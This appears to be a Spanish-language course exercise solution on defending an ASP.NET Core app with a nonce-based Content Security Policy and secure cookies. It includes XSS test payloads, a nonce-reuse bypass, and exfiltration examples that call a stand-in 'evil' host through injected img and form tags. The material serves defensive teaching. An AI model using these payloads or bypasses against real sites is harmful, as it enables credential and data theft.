# Objetivo 8 — Ejercicio de Defensa .NET #2: Content Security Policy y cookies seguras

## Consigna

La codificación de salida es la defensa principal contra XSS, pero una buena **CSP** limita el daño cuando algo se escapa. Se pide **defensa en profundidad** en una app ASP.NET Core que sirve un frontend Angular/React.

1. Middleware que agregue en cada respuesta: `Content-Security-Policy` (con `default-src 'self'`, sin `'unsafe-inline'`/`'unsafe-eval'` en `script-src`, `object-src 'none'`, `base-uri 'self'`, `frame-ancestors 'none'`), `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`.
2. **Nonce** criptográfico por petición (`RandomNumberGenerator`), en la cabecera CSP y en el atributo `nonce` de los scripts propios. Explicar por qué debe ser distinto en cada respuesta.
3. Cookie de autenticación con `HttpOnly`, `Secure` y `SameSite` (Strict o Lax, justificando).
4. Probar la política (inyección inline desde consola/Burp y capturar el error); probar CSP en modo **Report-Only** con endpoint `report-to`.
5. ¿Qué ataques de XSS **no** detiene una CSP? ¿Por qué **no reemplaza** al output encoding?
6. ¿Por qué una CSP con `script-src 'self' 'unsafe-inline'` casi no protege?

---

## 1-2) `SecurityHeadersMiddleware.cs` (completo)

```csharp
using System.Security.Cryptography;

public class SecurityHeadersMiddleware
{
    private readonly RequestDelegate _next;
    public SecurityHeadersMiddleware(RequestDelegate next) => _next = next;

    public async Task InvokeAsync(HttpContext context)
    {
        // (2) nonce aleatorio por peticion (128 bits), base64
        var nonce = Convert.ToBase64String(RandomNumberGenerator.GetBytes(16));

        // guardarlo para que las vistas lo pongan en <script nonce="...">
        context.Items["CspNonce"] = nonce;

        // agregar las cabeceras ANTES de escribir el cuerpo
        context.Response.OnStarting(() =>
        {
            var h = context.Response.Headers;

            // (1) CSP estricta: sin unsafe-inline / unsafe-eval; inline solo con nonce
            h["Content-Security-Policy"] =
                "default-src 'self'; " +
                $"script-src 'self' 'nonce-{nonce}'; " +
                "style-src 'self'; " +
                "img-src 'self' data:; " +
                "font-src 'self'; " +
                "connect-src 'self'; " +
                "object-src 'none'; " +
                "base-uri 'self'; " +
                "frame-ancestors 'none'; " +
                "form-action 'self'";

            h["X-Content-Type-Options"] = "nosniff";
            h["Referrer-Policy"] = "strict-origin-when-cross-origin";
            h["X-Frame-Options"] = "DENY"; // defensa extra (navegadores viejos sin frame-ancestors)

            return Task.CompletedTask;
        });

        await _next(context);
    }
}
```

**Uso del nonce en la vista** (Razor):

```cshtml
<script nonce="@Context.Items["CspNonce"]">
  // script propio -> permitido por el nonce
</script>
```

> En un SPA Angular/React el bundle externo (`/bundle.js`) ya está permitido por `script-src 'self'`; el nonce es para los `<script>` **inline** (por ej. el runtime de webpack necesita `__webpack_nonce__ = <nonce>`, o se inyecta el nonce en el `index.html` al servirlo).

### ¿Por qué el nonce debe ser distinto en cada respuesta?

Porque si fuera **estático o predecible**, el atacante que logra inyectar HTML puede incluir `<script nonce="VALOR_CONOCIDO">...</script>` y **la CSP lo ejecutaría** — el nonce deja de ser un secreto y la política se bypassea. (Es exactamente la falla del **Objetivo 3**: nonce `NDM5OTA=` fijo = base64("43990"), reutilizable → inyección de `<script nonce="NDM5OTA=">`.) Con un **nonce aleatorio nuevo por respuesta**, el contenido inyectado se guarda/refleja **antes** de que exista el nonce de esa carga, y como cambia en cada request el atacante **no puede adivinarlo** → el `<script>` inyectado no lleva un nonce válido y el navegador lo bloquea.

---

## 3) `Program.cs` (completo) — cookie segura + orden del middleware

```csharp
using Microsoft.AspNetCore.Authentication.Cookies;

var builder = WebApplication.CreateBuilder(args);

builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
    .AddCookie(options =>
    {
        options.Cookie.HttpOnly     = true;                          // JS no puede leerla (document.cookie)
        options.Cookie.SecurePolicy = CookieSecurePolicy.Always;     // solo por HTTPS
        options.Cookie.SameSite     = SameSiteMode.Strict;           // ver justificacion abajo
        options.Cookie.Name         = "__Host-auth";                 // prefijo __Host- (exige Secure, Path=/ , sin Domain)
        options.ExpireTimeSpan      = TimeSpan.FromMinutes(30);
        options.SlidingExpiration   = true;
    });

var app = builder.Build();

app.UseHttpsRedirection();

// (orden) el middleware de cabeceras va TEMPRANO, para cubrir TODAS las respuestas
// (incluidos archivos estaticos y el index.html del SPA)
app.UseMiddleware<SecurityHeadersMiddleware>();

app.UseStaticFiles();
app.UseAuthentication();
app.UseAuthorization();

// (4) endpoint que recibe los reportes de violacion de CSP
app.MapPost("/csp-report", async (HttpContext ctx, ILogger<Program> log) =>
{
    using var reader = new StreamReader(ctx.Request.Body);
    var body = await reader.ReadToEndAsync();           // content-type: application/csp-report o reports+json
    log.LogWarning("CSP violation: {Report}", body);
    return Results.NoContent();
});

app.Run();
```

### Justificación de `SameSite`

- **`Strict`** (elegida): la cookie **nunca** viaja en peticiones cross-site, ni siquiera en navegaciones top-level desde un link externo → **máxima** protección CSRF. Para un **panel de soporte/admin de Bitsion** (sensible, de uso interno, al que no se entra siguiendo links desde emails externos) es la opción correcta: el pequeño costo de UX (si venís de un link externo, en la primera navegación aparecés deslogueado) no aplica a este flujo.
- **`Lax`** sería la alternativa pragmática para apps públicas que **sí** necesitan "clic en link externo → seguir logueado": manda la cookie en navegaciones top-level `GET`, pero no en `POST`/subrecursos cross-site (buena protección CSRF conservando UX).
- El prefijo **`__Host-`** fuerza `Secure`, `Path=/` y sin `Domain`, endureciendo contra fijación/subdominios.

---

## 4) Probar la política

### a) Inyección inline bloqueada (consola / Burp)

Con la CSP activa, intentar ejecutar un inline (desde la Consola de DevTools, o inyectando `<script>alert(1)</script>` / `<img src=x onerror=alert(1)>` vía Burp en un campo reflejado) produce en el navegador:

```
Refused to execute inline script because it violates the following Content Security Policy
directive: "script-src 'self' 'nonce-<aleatorio>'". Either the 'unsafe-inline' keyword,
a hash ('sha256-...'), or a nonce ('nonce-...') is required to enable inline execution.
```

y para `onerror`:

```
Refused to execute inline event handler because it violates the following CSP directive:
"script-src 'self' 'nonce-...'". ...
```

El script propio con `nonce="<el-de-esa-respuesta>"` **sí** ejecuta; cualquier inline sin nonce válido se bloquea.

### b) Modo Report-Only (no bloquea, solo reporta)

Para desplegar sin romper nada, primero se usa la variante **`-Report-Only`**: el navegador **no bloquea** pero **envía un reporte** de cada violación. En el middleware (en vez de, o además de, la cabeceza bloqueante):

```csharp
h["Content-Security-Policy-Report-Only"] =
    "default-src 'self'; " +
    $"script-src 'self' 'nonce-{nonce}'; " +
    "object-src 'none'; base-uri 'self'; frame-ancestors 'none'; " +
    "report-uri /csp-report; report-to csp-endpoint";

// Reporting API moderna (report-to apunta a un grupo definido aqui):
h["Report-To"] =
    "{\"group\":\"csp-endpoint\",\"max_age\":10886400," +
    "\"endpoints\":[{\"url\":\"/csp-report\"}]}";
```

El endpoint `/csp-report` (ya registrado en `Program.cs`) loguea cada violación. Flujo recomendado: **Report-Only** → revisar reportes → ajustar la policy (p. ej. nonce en los inline legítimos) → recién ahí pasar a la cabecera **bloqueante**.

---

## 5) ¿Qué ataques de XSS NO detiene una CSP? ¿Por qué no reemplaza al output encoding?

**Una CSP bien hecha limita el daño, pero NO cierra el agujero.** No detiene:

- **Script gadgets / hosts permitidos:** si `script-src 'self'` (o permite un CDN) y en ese origen hay un **endpoint JSONP** (`/api?callback=CODIGO_ATACANTE`), una **librería vieja/vulnerable** (AngularJS, etc.) o un **archivo subido** servido como JS, el atacante carga su código "desde un origen permitido" → la CSP lo aprueba. El `'self'` no distingue "mi JS" de "JSON que refleja tu callback".
- **Robo de datos SIN ejecutar script (HTML injection):** aunque no corra JS, inyectar `<img src="https://evil/?leak="+...>`, **dangling markup**, `<form action="https://evil">` encima del login, o CSS injection, puede **exfiltrar** datos/credenciales. Si la policy deja `img-src`/`connect-src`/`form-action` laxos, la fuga pasa.
- **`javascript:` URIs, DOM clobbering, mutation XSS** y vectores que no necesitan inline script.
- **Navegadores/configuraciones** que no aplican la CSP de forma uniforme.

**Por qué no reemplaza al output encoding:** la CSP es una **mitigación de segunda capa** (reduce el radio de explosión), no arregla la vulnerabilidad. El bug real —**salida sin codificar**— solo se corrige con **codificación/sanitización contextual en la salida**, que elimina la inyección en su origen. La CSP se puede **bypassear** (gadgets, hosts permitidos, misconfig, nonce reutilizado) y **no hace nada** contra el robo de datos sin script. Orden correcto: **encoding primero, CSP como refuerzo**.

## 6) ¿Por qué `script-src 'self' 'unsafe-inline'` casi no protege?

Porque **`'unsafe-inline'` vuelve a habilitar exactamente los vectores de XSS más comunes**: `<script>...</script>` inline, manejadores `onerror=`/`onclick=`, etc. Esos son justo los payloads que un XSS usa. Con `'unsafe-inline'`:

- El inyectado `<script>alert(document.cookie)</script>` **ejecuta** sin problema.
- El atacante **ni siquiera necesita un nonce** (todo inline está permitido). Y si combinás `'unsafe-inline'` con un nonce/hash, los navegadores modernos **ignoran `'unsafe-inline'`** por compatibilidad — pero si pusiste **solo** `'self' 'unsafe-inline'` (sin nonce/hash), no hay tal salvataje.

Lo único que sigue restringiendo es la **carga de scripts externos de otros hosts** (beneficio menor). Contra XSS, una CSP con `'unsafe-inline'` en `script-src` es prácticamente decorativa: por eso la policy de este ejercicio usa **nonce** y **prohíbe `'unsafe-inline'`/`'unsafe-eval'`**.

---

## Lo que deja el ejercicio

- **Defensa en profundidad:** output encoding (capa 1) + CSP estricta con **nonce por petición** + cabeceras (`nosniff`, `Referrer-Policy`, `frame-ancestors`) + **cookie `HttpOnly`/`Secure`/`SameSite`** (capa 2).
- El **nonce aleatorio por respuesta** es lo que hace útil al nonce; estático = bypass (Objetivo 3).
- **Report-Only + report-to** permiten desplegar CSP sin romper, observando violaciones antes de bloquear.
- La CSP **no** reemplaza al encoding: no frena gadgets en hosts permitidos ni el robo de datos por HTML injection, y `'unsafe-inline'` la vuelve casi inútil contra XSS.
